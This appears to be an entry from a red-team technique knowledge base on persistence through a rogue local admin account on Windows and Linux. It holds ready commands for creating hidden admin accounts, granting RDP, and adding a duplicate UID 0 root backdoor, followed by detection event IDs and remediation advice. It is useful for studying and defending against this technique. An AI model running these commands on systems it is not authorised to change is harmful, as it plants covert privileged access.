---
id: PERS-LOCAL-ACCOUNT
title: "Rogue Local Admin Account"
category: persistence
attack: ["T1136.001", "T1098"]
platforms: ["windows", "linux"]
tags: ["account-creation", "privilege-escalation", "local-admin", "sudo"]
tools: ["net", "powershell", "useradd", "usermod"]
risk: high
---
# Rogue Local Admin Account

> **ATT&CK:** T1136.001, T1098 · **Category:** Persistence · **Platforms:** windows, linux · **OPSEC risk:** high

## Overview

Creates a new local account (or adds one to a privileged group) to provide a clean, independent credential for re-entry that is not tied to any compromised password. Operators use it to maintain access after remediation of the original foothold, since the account persists across reboots and patching. On Windows the account is added to Administrators (and optionally Remote Desktop Users); on Linux it is granted sudo/wheel, or a duplicate UID 0 account is created as a root-equivalent backdoor.

## Commands

```bash
# Windows: create a local user and add it to the local Administrators group.
net user <USER> <PASSWORD> /add && net localgroup administrators <USER> /add
# PowerShell equivalent of local admin creation.
New-LocalUser -Name <USER> -Password (ConvertTo-SecureString '<PASSWORD>' -AsPlainText -Force); Add-LocalGroupMember -Group Administrators -Member <USER>
# Optionally grant the new account RDP access for interactive re-entry.
net localgroup "Remote Desktop Users" <USER> /add
# Linux (Debian): create a user with a shell and grant sudo (use wheel on RHEL).
useradd -m -s /bin/bash <USER> && echo '<USER>:<PASSWORD>' | chpasswd && usermod -aG sudo <USER>
# Linux: duplicate UID 0 account (-o) acting as a hidden root-equivalent backdoor.
useradd -o -u 0 -g 0 -M -d /root -s /bin/bash <USER>
# Verify the Windows account / list any UID 0 accounts on Linux.
net user <USER> ; awk -F: '($3==0){print $1}' /etc/passwd
```

## Detection & OPSEC

New admin accounts are rare and therefore very high-fidelity for defenders. Windows logs Security Event ID 4720 (account created), 4722 (enabled), 4724 (password set), and crucially 4732 (member added to a security-enabled local group, i.e. Administrators) — or 4728 for domain global groups; net.exe/net1.exe and PowerShell execution also appear in 4688 with command lines, and a new profile directory is created. On Linux, useradd/usermod write to /var/log/auth.log or /var/log/secure ('new user: name=...'), and /etc/passwd, /etc/shadow, and /etc/group are modified (catchable by FIM/auditd). A second UID 0 entry is an unambiguous backdoor indicator. Attackers sometimes hide Windows accounts via the Winlogon SpecialAccounts\UserList key, so that key should itself be monitored.

## Remediation

Alert on all account-creation and privileged-group-change events — Windows 4720, 4732, 4728, 4724 — and treat any new member of Administrators/Domain Admins as an incident. On Linux, apply FIM/auditd on /etc/passwd, /etc/shadow, /etc/group, alert on useradd/usermod execution, and continuously check for UID 0 accounts other than root (awk -F: '$3==0' /etc/passwd) and for unexpected sudo/wheel members. Manage privileged access centrally (IdP/LDAP, PAM/just-in-time admin) so standing local admins are anomalies; deploy Microsoft LAPS for local-admin passwords and admin tiering/Protected Users. Run regular account reconciliation, disable unused accounts, and monitor the Winlogon SpecialAccounts\UserList registry key for hidden accounts.

## References

- https://attack.mitre.org/techniques/T1136/001/
- https://attack.mitre.org/techniques/T1098/
- https://learn.microsoft.com/en-us/windows/security/threat-protection/auditing/event-4720

